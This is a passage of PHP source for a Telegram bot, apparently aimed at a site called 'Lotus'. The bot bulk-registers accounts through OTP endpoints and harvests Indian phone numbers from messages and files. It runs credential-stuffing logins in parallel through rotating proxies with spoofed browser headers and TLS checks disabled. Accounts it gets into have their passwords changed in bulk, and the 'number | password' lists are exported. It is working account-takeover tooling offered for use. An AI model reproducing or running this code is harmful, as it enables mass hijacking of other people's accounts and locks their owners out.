
        if (!empty($json['token']) || !empty($json['access_token']) || !empty($json['data']['token']) || !empty($json['data']['access_token'])) {
            return true;
        }
        if (!empty($json['success']) || (!empty($json['status']) && in_array(strtolower((string)$json['status']), ['success', 'ok', 'true', '1', 'registered'], true))) {
            return true;
        }
        $msg = strtolower((string)($json['message'] ?? $json['msg'] ?? $json['data']['message'] ?? ''));
        if ($msg !== '' && (strpos($msg, 'register') !== false || strpos($msg, 'success') !== false || strpos($msg, 'created') !== false) && strpos($msg, 'fail') === false) {
            return true;
        }
    }
    return false;
}

function extractPhoneFromMsgs($msgs) {
    if (!is_array($msgs)) return null;
    $counts = [];
    foreach ($msgs as $msg) {
        $text = is_array($msg) ? extractMsgBody($msg) : (is_scalar($msg) ? (string)$msg : '');
        if ($text === '') continue;
        if (preg_match_all('/(?<!\d)(?:\+91|91|0)?([6-9]\d{9})(?!\d)/', $text, $m)) {
            foreach ($m[1] as $p) {
                $cp = cleanPhone($p);
                if ($cp) $counts[$cp] = ($counts[$cp] ?? 0) + 1;
            }
        }
    }
    if (empty($counts)) return null;
    arsort($counts);
    return (string)array_key_first($counts);
}

function cleanPhone($raw) {
    $d = preg_replace('/\D/', '', (string)$raw);
    if (strlen($d) == 12 && substr($d, 0, 2) == '91') $d = substr($d, 2);
    elseif (strlen($d) == 11 && substr($d, 0, 1) == '0') $d = substr($d, 1);
    if (strlen($d) > 10) $d = substr($d, -10);
    if (strlen($d) == 10 && in_array($d[0], ['6','7','8','9'])) return $d;
    return null;
}

function extractPhonesFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    if (preg_match_all('/(?<!\d)(?:\+91|91|0)?([6-9]\d{9})(?!\d)/', $text, $m)) {
        foreach ($m[1] as $raw) {
            $p = cleanPhone($raw);
            if ($p) $found[$p] = true;
        }
    }
    foreach (preg_split('/[\s,;|:\r\n]+/', $text) as $tok) {
        $p = cleanPhone($tok);
        if ($p) $found[$p] = true;
    }
    return array_keys($found);
}

function parseBulkPasswords($text, $maxItems = 10, $defaultPass = LOTUS_PASSWORD) {
    $raw = trim((string)$text);
    if ($raw === '' || in_array(strtolower($raw), ['default', 'pass'])) {
        return [$defaultPass];
    }
    $parts = preg_split('/[\r\n,]+/', $raw);
    $list = [];
    foreach ($parts as $p) {
        $p = trim($p);
        if ($p === '') continue;
        if (!in_array($p, $list, true)) {
            $list[] = $p;
            if (count($list) >= $maxItems) break;
        }
    }
    return $list;
}

function downloadTelegramFileContent($fileId) {
    $info = tg('getFile', ['file_id' => $fileId]);
    $filePath = $info['result']['file_path'] ?? '';
    if ($filePath === '') return null;

    $dlUrl = 'https://api.telegram.org/file/bot' . BOT_TOKEN . '/' . ltrim($filePath, '/');
    $ch = curl_init($dlUrl);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 30,
        CURLOPT_CONNECTTIMEOUT => 8,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    $content = curl_exec($ch);
    $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($code != 200 || $content === false || $content === '') return null;
    return (string)$content;
}

function extractPhonesFromFile($fileId) {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) return null;
    return extractPhonesFromText($content);
}

function browserHeaders($jsonBody = false, $token = null) {
    $h = [
        'Accept: application/json, text/plain, */*',
        'Accept-Language: en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
        'Cache-Control: no-cache',
        'Pragma: no-cache',
        'User-Agent: Mozilla/5.0 (Linux; Android 13; SM-A5560) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        'sec-ch-ua: "Not-A.Brand";v="99", "Chromium";v="124"',
        'sec-ch-ua-mobile: ?1',
        'sec-ch-ua-platform: "Android"',
        'Origin: ' . SITE_REFER_URL,
        'Referer: ' . SITE_REFER_URL . '/',
    ];
    if ($jsonBody) {
        $h[] = 'Content-Type: application/json';
    }
    if ($token) {
        $h[] = 'Authorization: Bearer ' . $token;
    } elseif ($jsonBody) {
        $h[] = 'Authorization: Bearer null';
    }
    return $h;
}

function buildLotusSendOtpHandle($phone, $proxy = null) {
    $ch = curl_init(LOTUS_SEND_OTP);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode(['type' => 'registration','mobile' => $phone,'countrycode' => '91']),
        CURLOPT_HTTPHEADER => browserHeaders(true),
        CURLOPT_TIMEOUT => 6, CURLOPT_CONNECTTIMEOUT => 2.5, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function buildLotusRegisterHandle($phone, $otp, $password = LOTUS_PASSWORD, $proxy = null) {
    $ch = curl_init(LOTUS_REGISTER);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'userid' => '', 'mobile' => $phone, 'password' => (string)$password,
            'otp' => (int)$otp, 'isDownLine' => false, 'refer_code' => null, 'country_code' => '91', 'affiliate_code' => null,
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true),
        CURLOPT_TIMEOUT => 6, CURLOPT_CONNECTTIMEOUT => 2.5, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function buildLotusLoginHandle($phone, $password, $cookieJar = null, $proxy = null) {
    $ch = curl_init(LOTUS_LOGIN);
    $opts = [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'userid' => (string)$phone,
            'type' => 'phone',
            'password' => (string)$password,
            'countrycode' => '91',
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true),
        CURLOPT_TIMEOUT => 3.5, CURLOPT_CONNECTTIMEOUT => 1.5, CURLOPT_SSL_VERIFYPEER => false,
    ];
    if ($cookieJar) {
        $opts[CURLOPT_COOKIEJAR] = $cookieJar;
        $opts[CURLOPT_COOKIEFILE] = $cookieJar;
    }
    curl_setopt_array($ch, $opts);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function extractAuthTokenFromJson($json, $depth = 0) {
    if (!is_array($json) || $depth > 5) return null;

    $tokenKeys = [
        'token', 'access_token', 'accesstoken', 'jwt',
        'auth_token', 'authtoken', 'session_token', 'sessiontoken', 'bearer_token'
    ];

    foreach ($json as $k => $v) {
        $lk = strtolower((string)$k);
        if (is_string($v) && trim($v) !== '' && in_array($lk, $tokenKeys, true)) {
            $clean = preg_replace('/^Bearer\s+/i', '', trim($v));
            if ($clean !== '') return $clean;
        }
    }

    foreach ($json as $v) {
        if (is_array($v)) {
            $found = extractAuthTokenFromJson($v, $depth + 1);
            if ($found !== null) return $found;
        }
    }

    return null;
}

function isLoginSuccessResponse($code, $rawBody, $json) {
    if ($code < 200 || $code >= 300 || !is_array($json)) return false;
    if (isset($json['success']) && $json['success'] === false) return false;
    if (isset($json['status']) && in_array(strtolower((string)$json['status']), ['false', 'fail', 'failed', 'error', '0'])) return false;

    if (!empty($json['success']) || (!empty($json['status']) && in_array(strtolower((string)$json['status']), ['success', 'ok', 'true', '1']))) {
        return true;
    }
    if (!empty($json['token']) || !empty($json['access_token']) || !empty($json['data']['token']) || !empty($json['data']['access_token']) || !empty($json['data']['userid']) || !empty($json['data']['user_id'])) {
        return true;
    }
    $msg = strtolower((string)($json['message'] ?? $json['msg'] ?? $json['data']['message'] ?? ''));
    if ($msg !== '' && (strpos($msg, 'login success') !== false || strpos($msg, 'logged in') !== false)) {
        return true;
    }
    return false;
}

function isChangePasswordSuccess($code, $json) {
    if ($code < 200 || $code >= 300) return false;
    if (!is_array($json)) return false;
    if (isset($json['success']) && $json['success'] === false) return false;
    if (isset($json['status']) && in_array(strtolower((string)$json['status']), ['false', 'fail', 'failed', 'error', '0'])) return false;

    if (!empty($json['success']) || (!empty($json['status']) && in_array(strtolower((string)$json['status']), ['success', 'ok', 'true', '1']))) {
        return true;
    }
    $msg = strtolower((string)($json['message'] ?? $json['msg'] ?? $json['data']['message'] ?? ''));
    if ($msg !== '' && strpos($msg, 'password') !== false && (
        strpos($msg, 'changed') !== false || strpos($msg, 'updated') !== false || strpos($msg, 'success') !== false || strpos($msg, 'reset') !== false
    )) {
        return true;
    }
    return false;
}

function formatLoginFailureReason($code, $rawBody, $json, $curlErrNo, $curlErrStr) {
    if ($curlErrNo !== 0) {
        $cleanErr = substr(preg_replace('/\s+/', ' ', (string)$curlErrStr), 0, 28);
        return 'ERR(' . $curlErrNo . ':' . $cleanErr . ')';
    }
    if ($code === 0) {
        return 'TIMEOUT/NO_RESP';
    }
    $errMsg = is_array($json)
        ? (string)($json['message'] ?? $json['msg'] ?? $json['error'] ?? $json['data']['message'] ?? '')
        : trim(strip_tags((string)$rawBody));
    $cleanMsg = substr(preg_replace('/\s+/', ' ', $errMsg), 0, 28);
    if ($cleanMsg !== '') {
        return 'HTTP_' . $code . ':' . $cleanMsg;
    }
    if (!is_array($json)) {
        return 'HTTP_' . $code . ':BAD_RESP';
    }
    return 'HTTP_' . $code . ':FAIL';
}

function runParallelCurlHandles(array $handlesMap, $uid = 0, $runEpoch = null) {
    $results = [];
    if (empty($handlesMap)) return $results;

    $mh = curl_multi_init();
    if (function_exists('curl_multi_setopt')) {
        @curl_multi_setopt($mh, CURLMOPT_MAXCONNECTS, BATCH_SIZE);
    }
    foreach ($handlesMap as $key => $ch) {
        curl_multi_add_handle($mh, $ch);
    }

    $active = null;
    do {
        if ($uid > 0 && isRunAborted($uid, $runEpoch)) break;
        $mrc = curl_multi_exec($mh, $active);
        if ($active) curl_multi_select($mh, 0.01);
    } while ($active && $mrc == CURLM_OK);

    foreach ($handlesMap as $key => $ch) {
        $raw = curl_multi_getcontent($ch);
        $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $curlErrNo = (int)curl_errno($ch);
        $curlErrStr = (string)curl_error($ch);
        curl_multi_remove_handle($mh, $ch);
        curl_close($ch);

        $results[$key] = [
            'raw' => $raw,
            'code' => $code,
            'errno' => $curlErrNo,
            'error' => $curlErrStr,
            'json' => json_decode((string)$raw, true),
        ];
    }
    curl_multi_close($mh);
    return $results;
}

function parallelLoginBatch($phonePassPairs, $uid = 0, $runEpoch = null) {
    if (empty($phonePassPairs)) return [];
    if ($uid > 0 && isRunAborted($uid, $runEpoch)) return [];
    $proxyPool = loadSavedProxies();
    $poolCount = count($proxyPool);

    $handles = [];
    $usedProxies = [];
    $proxyIdxMap = [];
    $idxCounter = 0;

    foreach ($phonePassPairs as $key => $pair) {
        $pxIdx = $idxCounter;
        $px = $pair['proxy'] ?? (
            $poolCount > 0 ? $proxyPool[$pxIdx % $poolCount] : null
        );
        $usedProxies[$key] = $px;
        $proxyIdxMap[$key] = $pxIdx;
        $handles[$key] = buildLotusLoginHandle($pair['phone'], $pair['pass'], null, $px);
        $idxCounter++;
    }

    $rawRes = runParallelCurlHandles($handles, $uid, $runEpoch);
    if ($uid > 0 && isRunAborted($uid, $runEpoch)) return [];

    $res = [];
    $retryCandidates = [];

    foreach ($phonePassPairs as $key => $pair) {
        $r = $rawRes[$key] ?? ['raw' => '', 'code' => 0, 'errno' => 0, 'error' => '', 'json' => null];
        if (isLoginSuccessResponse($r['code'], $r['raw'], $r['json'])) {
            $res[$key] = [
                'ok' => true,
                'token' => extractAuthTokenFromJson($r['json']),
                'proxy' => $usedProxies[$key] ?? null,
                'reason' => 'OK',
            ];
        } else {
            $reason = formatLoginFailureReason($r['code'], $r['raw'], $r['json'], $r['errno'], $r['error']);
            $res[$key] = [
                'ok' => false,
                'token' => null,
                'proxy' => $usedProxies[$key] ?? null,
                'reason' => $reason,
            ];
            $isHardAuthFail = ($r['code'] > 0 && $r['errno'] === 0 && in_array($r['code'], [400, 401, 403, 404, 422], true));
            if (!$isHardAuthFail) {
                $retryCandidates[$key] = [
                    'phone' => $pair['phone'],
                    'pass' => $pair['pass'],
                    'pxIdx' => ($proxyIdxMap[$key] ?? 0) + 1,
                ];
            }
        }
    }

    if (!empty($retryCandidates) && (!($uid > 0) || !isRunAborted($uid, $runEpoch))) {
        $maxTries = min(max(1, $poolCount + 1), MAX_PROXY_LOGIN_TRIES);
        for ($t = 1; $t <= $maxTries && !empty($retryCandidates); $t++) {
            if ($uid > 0 && isRunAborted($uid, $runEpoch)) break;

            $retryHandles = [];
            $retryPxMap = [];
            foreach ($retryCandidates as $key => $rc) {
                if ($poolCount > 0 && $t <= $poolCount) {
                    $px = $proxyPool[(($rc['pxIdx'] + $t - 1) % $poolCount)];
                } else {
                    $px = null;
                }
                $retryPxMap[$key] = $px;
                $retryHandles[$key] = buildLotusLoginHandle($rc['phone'], $rc['pass'], null, $px);
            }

            $retryRaw = runParallelCurlHandles($retryHandles, $uid, $runEpoch);
            if ($uid > 0 && isRunAborted($uid, $runEpoch)) break;

            $nextRetry = [];
            foreach ($retryCandidates as $key => $rc) {
                $rr = $retryRaw[$key] ?? ['raw' => '', 'code' => 0, 'errno' => 0, 'error' => '', 'json' => null];
                $pxUsed = $retryPxMap[$key] ?? null;
                if (isLoginSuccessResponse($rr['code'], $rr['raw'], $rr['json'])) {
                    $res[$key] = [
                        'ok' => true,
                        'token' => extractAuthTokenFromJson($rr['json']),
                        'proxy' => $pxUsed,
                        'reason' => 'OK',
                    ];
                } else {
                    $reason = formatLoginFailureReason($rr['code'], $rr['raw'], $rr['json'], $rr['errno'], $rr['error']);
                    $res[$key] = [
                        'ok' => false,
                        'token' => null,
                        'proxy' => $pxUsed,
                        'reason' => $reason,
                    ];
                    $isHardAuthFail = ($rr['code'] > 0 && $rr['errno'] === 0 && in_array($rr['code'], [400, 401, 403, 404, 422], true));
                    if (!$isHardAuthFail) {
                        $nextRetry[$key] = $rc;
                    }
                }
            }
            $retryCandidates = $nextRetry;
        }
    }

    return $res;
}

function parallelChangePassBatch($passTasks, $uid = 0, $runEpoch = null) {
    if (empty($passTasks)) return [];
    if ($uid > 0 && isRunAborted($uid, $runEpoch)) return [];
    $handles = [];
    foreach ($passTasks as $key => $task) {
        $ch = curl_init(LOTUS_CHANGE_PASSWORD);
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => [
                'current_password' => (string)$task['curr_pass'],
                'password' => (string)$task['new_pass'],
                'confirm_password' => (string)$task['new_pass'],
            ],
            CURLOPT_HTTPHEADER => browserHeaders(false, $task['token']),
            CURLOPT_TIMEOUT => 5,
            CURLOPT_CONNECTTIMEOUT => 2,
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($ch, $task['proxy'] ?? getNextProxyFromPool());
        $handles[$key] = $ch;
    }

    $rawRes = runParallelCurlHandles($handles, $uid, $runEpoch);
    if ($uid > 0 && isRunAborted($uid, $runEpoch)) return [];

    $res = [];
    foreach ($passTasks as $key => $task) {
        $r = $rawRes[$key] ?? ['raw' => '', 'code' => 0, 'errno' => 0, 'error' => '', 'json' => null];
        if (isChangePasswordSuccess($r['code'], $r['json'])) {
            $res[$key] = ['ok' => true, 'reason' => 'OK'];
        } else {
            $errMsg = is_array($r['json']) ? (string)($r['json']['message'] ?? $r['json']['msg'] ?? $r['json']['error'] ?? '') : '';
            $res[$key] = [
                'ok' => false,
                'reason' => 'FAIL(' . $r['code'] . ($errMsg !== '' ? ':' . substr($errMsg, 0, 22) : '') . ')',
            ];
        }
    }
    return $res;
}

function liveScanTerminalParts(array $items, $done, $okCount, $failCount, $pageIdx, $startedAt, $final = false, $cancelled = false, $title = 'LIVE LOGIN SCANNER', $okLabel = 'LOGGED IN', $failLabel = 'UNLOGIN') {
    $total = count($items);
    $pages = computePages($total);
    $totalPages = count($pages);
    $pageIdx = max(0, min($totalPages - 1, (int)$pageIdx));
    [$start, $end] = $pages[$pageIdx];
    $pNum = $pageIdx + 1;

    $elapsed = max(0, time() - (int)$startedAt);
    $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);

    $parts = [];
    $parts[] = ['🤖', null];
    $parts[] = [" {$title} [⏱ $timerStr] — PAGE $pNum/$totalPages\n", null];
    $parts[] = ["━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📊', null];
    $parts[] = [" TOTAL: $total | ✅ {$okLabel}: $okCount | ❌ {$failLabel}: $failCount\n\n", null];

    for ($i = $start; $i < $end; $i++) {
        $it = $items[$i] ?? null;
        if (!$it) continue;
        $phone = $it['phone'] ?? 'N/A';
        $ipLabel = formatProxyLabelForLog($it['proxy'] ?? null);
        $st = $it['status'] ?? 'pending';

        $parts[] = ['⭐', null];
        $parts[] = [" $phone [$ipLabel] ", null];

        if ($st === 'ok') {
            $parts[] = ['✅', null];
            $parts[] = [" " . ($it['ok_text'] ?? 'SUCCESS') . "\n", null];
        } elseif ($st === 'fail') {
            $parts[] = ['❌', null];
            $parts[] = [" " . ($it['error'] ?? 'REJECT') . "\n", null];
        } elseif ($st === 'running') {
            $parts[] = ['⏳', null];
            $parts[] = [" TRYING...\n", null];
        } else {
            $parts[] = ['⏳', null];
            $parts[] = [" PENDING\n", null];
        }
    }

    $parts[] = ["\n━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📈', null];
    $parts[] = [" PROGRESS: $done/$total | PAGE: $pNum/$totalPages\n", null];
    $parts[] = ['🏁', null];
    $parts[] = [$cancelled ? " CANCELLED\n" : ($final ? " COMPLETE\n" : " RUNNING... ({$elapsed}S)\n"), null];
    return $parts;
}

function liveScanTerminalKeyboard($pageIdx, $totalPages, $final = false, $prefix = 'login_page') {
    $rows = [];
    if ($totalPages > 1) {
        $nav = [];
        if ($pageIdx > 0) $nav[] = ['text' => math_font('PREV'), 'callback_data' => $prefix . ':' . ($pageIdx - 1), 'style' => 'primary'];
        if ($pageIdx < $totalPages - 1) $nav[] = ['text' => math_font('NEXT'), 'callback_data' => $prefix . ':' . ($pageIdx + 1), 'style' => 'primary'];
        if ($nav) $rows[] = $nav;
    }
    if (!$final) {
        $rows[] = [['text' => math_font('CANCEL'), 'callback_data' => 'term_cancel', 'style' => 'danger']];
    }
    return $rows ? ['inline_keyboard' => $rows] : null;
}

function runBulkChangePasswordScan($uid, $chat_id, $phones, $bulkPasswords, $newPassword) {
    clearCpassCancelled($uid);
    $runEpoch = getRunEpoch($uid);
    clearUserManualPage($uid);

    $proxyPool = loadSavedProxies();
    $poolCount = count($proxyPool);
    $total = count($phones);
    $startedAt = time();

    $items = [];
    foreach ($phones as $idx => $p) {
        $px = $poolCount > 0 ? $proxyPool[$idx % $poolCount] : null;
        $items[$idx] = [
            'phone' => $p,
            'proxy' => $px,
            'proxy_idx' => $idx,
            'status' => 'pending',
            'ok_text' => 'CHANGED',
            'error' => '',
        ];
    }

    $totalPages = count(computePages($total));
    $termState = [
        'chat_id' => $chat_id,
        'uid' => $uid,
        'total' => $total,
        'current_page' => 0,
        'done' => 0,
        'success' => 0,
        'failed' => 0,
        'items' => $items,
        'msg_id' => null,
        'cancelled' => false,
        'completed' => false,
        'started_at' => $startedAt,
        'title' => 'BULK PASS CHANGER',
        'ok_label' => 'CHANGED',
        'fail_label' => 'REJECT',
        'page_prefix' => 'cpass_page',
    ];

    $progMsg = send_premium(
        $chat_id,
        liveScanTerminalParts($items, 0, 0, 0, 0, $startedAt, false, false, 'BULK PASS CHANGER', 'CHANGED', 'REJECT'),
        liveScanTerminalKeyboard(0, $totalPages, false, 'cpass_page')
    );
    $progMsgId = $progMsg['result']['message_id'] ?? null;
    $termState['msg_id'] = $progMsgId;
    setTerminalState($uid, $termState);

    $changedList = [];
    $changedUpserts = [];
    $failedList = [];
    $checked = 0;
    $lastEdit = 0.0;
    $cancelledMidRun = false;

    foreach (array_chunk(array_keys($items), CPASS_CONCURRENCY) as $chunkIndices) {
        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        $remIndices = $chunkIndices;
        foreach ($remIndices as $idx) {
            $items[$idx]['status'] = 'running';
        }

        $nowF = microtime(true);
        if ($progMsgId && (($nowF - $lastEdit) >= PROGRESS_INTERVAL)) {
            $lastEdit = $nowF;
            $pg = pickDisplayPage($termState, $uid);
            edit_premium(
                $chat_id,
                $progMsgId,
                liveScanTerminalParts($items, $checked, count($changedList), count($failedList), $pg, $startedAt, false, false, 'BULK PASS CHANGER', 'CHANGED', 'REJECT'),
                liveScanTerminalKeyboard($pg, $totalPages, false, 'cpass_page')
            );
        }

        $lastFailByIdx = [];
        foreach ($remIndices as $idx) {
            $lastFailByIdx[$idx] = 'REJECT';
        }

        foreach ($bulkPasswords as $currPass) {
            if (isRunAborted($uid, $runEpoch)) {
                $cancelledMidRun = true;
                break;
            }
            if (empty($remIndices)) break;

            $loginPairs = [];
            foreach ($remIndices as $idx) {
                $p = $items[$idx]['phone'];
                $loginPairs[$idx] = [
                    'phone' => $p,
                    'pass' => $currPass,
                    'proxy' => $items[$idx]['proxy'] ?? null,
                ];
            }
            $loginResults = parallelLoginBatch($loginPairs, $uid, $runEpoch);
            if (isRunAborted($uid, $runEpoch)) {
                $cancelledMidRun = true;
                break;
            }

            $passTasks = [];
            $nextRem = [];
            foreach ($remIndices as $idx) {
                $lr = $loginResults[$idx] ?? ['ok' => false, 'reason' => 'REJECT'];
                if (!empty($lr['ok'])) {
                    $okPx = $lr['proxy'] ?? ($items[$idx]['proxy'] ?? null);
                    $items[$idx]['proxy'] = $okPx;
                    recordIdProxyLogin($uid, $items[$idx]['phone'], $okPx);
                    $passTasks[$idx] = [
                        'phone' => $items[$idx]['phone'],
                        'curr_pass' => $currPass,
                        'new_pass' => $newPassword,
                        'token' => $lr['token'] ?? null,
                        'proxy' => $okPx,
                    ];
                } else {
                    if (!empty($lr['proxy'])) {
                        $items[$idx]['proxy'] = $lr['proxy'];
                    }
                    $lastFailByIdx[$idx] = $lr['reason'] ?? 'REJECT';
                    $nextRem[] = $idx;
                }
            }

            if (!empty($passTasks) && !isRunAborted($uid, $runEpoch)) {
                $passResults = parallelChangePassBatch($passTasks, $uid, $runEpoch);
                if (isRunAborted($uid, $runEpoch)) {
                    $cancelledMidRun = true;
                    break;
                }
                $chunkSuccessUpserts = [];
                foreach ($passTasks as $idx => $t) {
                    $p = $t['phone'];
                    $pr = $passResults[$idx] ?? ['ok' => false, 'reason' => 'REJECT'];
                    if (!empty($pr['ok'])) {
                        $items[$idx]['status'] = 'ok';
                        $items[$idx]['ok_text'] = 'CHANGED';
                        $changedList[] = $p . ' | ' . $newPassword;
                        $entry = ['phone' => $p, 'password' => $newPassword];
                        $changedUpserts[] = $entry;
                        $chunkSuccessUpserts[] = $entry;
                    } else {
                        $lastFailByIdx[$idx] = $pr['reason'] ?? 'REJECT';
                        $nextRem[] = $idx;
                    }
                }
                if (!empty($chunkSuccessUpserts)) {
                    upsertAccountsBulk($uid, $chunkSuccessUpserts);
                }
            }

            $remIndices = $nextRem;
        }

        if ($cancelledMidRun) break;

        foreach ($remIndices as $idx) {
            $p = $items[$idx]['phone'];
            $reason = $lastFailByIdx[$idx] ?? 'REJECT';
            $items[$idx]['status'] = 'fail';
            $items[$idx]['error'] = 'REJECT';
            $failedList[] = $p . ' | ' . $reason;
        }

        $checked += count($chunkIndices);
        $termState['items'] = $items;
        $termState['done'] = $checked;
        $termState['success'] = count($changedList);
        $termState['failed'] = count($failedList);
        setTerminalState($uid, $termState);

        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        $nowF = microtime(true);
        if ($progMsgId && (($nowF - $lastEdit) >= PROGRESS_INTERVAL || $checked >= $total)) {
            $lastEdit = $nowF;
            $pg = pickDisplayPage($termState, $uid);
            edit_premium(
                $chat_id,
                $progMsgId,
                liveScanTerminalParts($items, $checked, count($changedList), count($failedList), $pg, $startedAt, false, false, 'BULK PASS CHANGER', 'CHANGED', 'REJECT'),
                liveScanTerminalKeyboard($pg, $totalPages, false, 'cpass_page')
            );
        }
        if (function_exists('gc_collect_cycles')) @gc_collect_cycles();
    }

    if (!empty($changedUpserts)) {
        upsertAccountsBulk($uid, $changedUpserts);
    }

    if ($cancelledMidRun) return;

    $chCount = count($changedList);
    $flCount = count($failedList);
    $termState['items'] = $items;
    $termState['done'] = $checked;
    $termState['success'] = $chCount;
    $termState['failed'] = $flCount;
    $termState['completed'] = true;
    $termState['cancelled'] = false;
    setTerminalState($uid, $termState);

    if ($progMsgId) {
        $pg = pickDisplayPage($termState, $uid);
        edit_premium(
            $chat_id,
            $progMsgId,
            liveScanTerminalParts($items, $checked, $chCount, $flCount, $pg, $startedAt, true, false, 'BULK PASS CHANGER', 'CHANGED', 'REJECT'),
            liveScanTerminalKeyboard($pg, $totalPages, true, 'cpass_page')
        );
    }

    if ($chCount > 0) {
        $okFile = DATA_DIR . '/pass_changed_' . $uid . '_' . time() . '.txt';
        file_put_contents($okFile, implode("\n", $changedList) . "\n");
        sendDocument($chat_id, $okFile, "✅ <b>Password Changed Numbers ($chCount)</b>\nFormat: <code>number | password</code>");
        @unlink($okFile);
    }

    if ($flCount > 0) {
        $failFile = DATA_DIR . '/pass_failed_' . $uid . '_' . time() . '.txt';
        file_put_contents($failFile, implode("\n", $failedList) . "\n");
        sendDocument($chat_id, $failFile, "❌ <b>Password Change Failed / Unlogin ($flCount)</b>");
        @unlink($failFile);
    }

    send_premium($chat_id, [
        ['📋', null], [" BULK CHANGE PASSWORD COMPLETE!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" PROCESSED: $checked/$total\n", null],
        ['✅', null], [" CHANGED: $chCount\n", null],
        ['❌', null], [" REJECT / FAILED: $flCount\n", null],
        ['💼', null], [" TOTAL ACCOUNTS: " . getAccountCount($uid) . "\n", null],
        ['🔑', null], [" NEW PASSWORD: ", null], [$newPassword, null, 'code'],
        ["\n━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function runLiveLoginScan($uid, $chat_id, $phones, $bulkPasswords, array $linePassByPhone = []) {
    clearCpassCancelled($uid);
    $runEpoch = getRunEpoch($uid);
    clearUserManualPage($uid);

    $proxyPool = loadSavedProxies();
    $poolCount = count($proxyPool);
    $total = count($phones);
    $startTime = time();
    $fallbackPass = $bulkPasswords[0] ?? getUserCustomPassword($uid);
    $passTotal = count($bulkPasswords);

    $items = [];
    foreach ($phones as $idx => $phone) {
        $px = $poolCount > 0 ? $proxyPool[$idx % $poolCount] : null;
        $items[$idx] = [
            'phone' => $phone,
            'proxy' => $px,
            'proxy_idx' => $idx,
            'status' => 'pending',
            'ok_text' => 'LOGGED IN',
            'error' => '',
        ];
    }

    $totalPages = count(computePages($total));
    $termState = [
        'chat_id' => $chat_id,
        'uid' => $uid,
        'total' => $total,
        'current_page' => 0,
        'done' => 0,
        'success' => 0,
        'failed' => 0,
        'items' => $items,
        'msg_id' => null,
        'cancelled' => false,
        'completed' => false,
        'started_at' => $startTime,
        'title' => 'LIVE LOGIN SCANNER',
        'ok_label' => 'LOGGED IN',
        'fail_label' => 'REJECT',
        'page_prefix' => 'login_page',
    ];

    $progMsg = send_premium(
        $chat_id,
        liveScanTerminalParts($items, 0, 0, 0, 0, $startTime, false, false, 'LIVE LOGIN SCANNER', 'LOGGED IN', 'REJECT'),
        liveScanTerminalKeyboard(0, $totalPages, false, 'login_page')
    );
    $progMsgId = $progMsg['result']['message_id'] ?? null;
    $termState['msg_id'] = $progMsgId;
    setTerminalState($uid, $termState);

    $loggedIn = [];
    $loggedInUpserts = [];
    $proxyLogEntries = [];
    $unlogin = [];
    $checked = 0;
    $lastEdit = 0.0;
    $cancelledMidRun = false;

    foreach (array_chunk(array_keys($items), BATCH_SIZE) as $chunkIndices) {
        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        foreach ($chunkIndices as $idx) {
            if (($items[$idx]['status'] ?? 'pending') !== 'ok') {
                $items[$idx]['status'] = 'running';
            }
        }

        $nowF = microtime(true);
        if ($progMsgId && (($nowF - $lastEdit) >= PROGRESS_INTERVAL)) {
            $lastEdit = $nowF;
            $pg = pickDisplayPage($termState, $uid);
            edit_premium(
                $chat_id,
                $progMsgId,
                liveScanTerminalParts($items, $checked, count($loggedIn), count($unlogin), $pg, $startTime, false, false, 'LIVE LOGIN SCANNER', 'LOGGED IN', 'REJECT'),
                liveScanTerminalKeyboard($pg, $totalPages, false, 'login_page')
            );
        }

        $remIndices = $chunkIndices;
        $matchedPassByIdx = [];
        $matchedProxyByIdx = [];
        $lastReasonByIdx = [];
        $candidatesByIdx = [];

        foreach ($chunkIndices as $idx) {
            $phone = $items[$idx]['phone'];
            $lastReasonByIdx[$idx] = 'REJECT';
            $cands = [];
            if (isset($linePassByPhone[$phone]) && trim((string)$linePassByPhone[$phone]) !== '') {
                $cands[] = trim((string)$linePassByPhone[$phone]);
            }
            foreach ($bulkPasswords as $bp) {
                $bpTrim = trim((string)$bp);
                if ($bpTrim !== '' && !in_array($bpTrim, $cands, true)) {
                    $cands[] = $bpTrim;
                }
            }
            if (empty($cands)) {
                $cands[] = $fallbackPass;
            }
            $candidatesByIdx[$idx] = $cands;
        }

        $maxRounds = 0;
        foreach ($candidatesByIdx as $cands) {
            if (count($cands) > $maxRounds) $maxRounds = count($cands);
        }

        for ($round = 0; $round < $maxRounds && !empty($remIndices); $round++) {
            if (isRunAborted($uid, $runEpoch)) {
                $cancelledMidRun = true;
                break;
            }

            $loginPairs = [];
            foreach ($remIndices as $idx) {
                $cands = $candidatesByIdx[$idx] ?? [$fallbackPass];
                if (!isset($cands[$round])) continue;
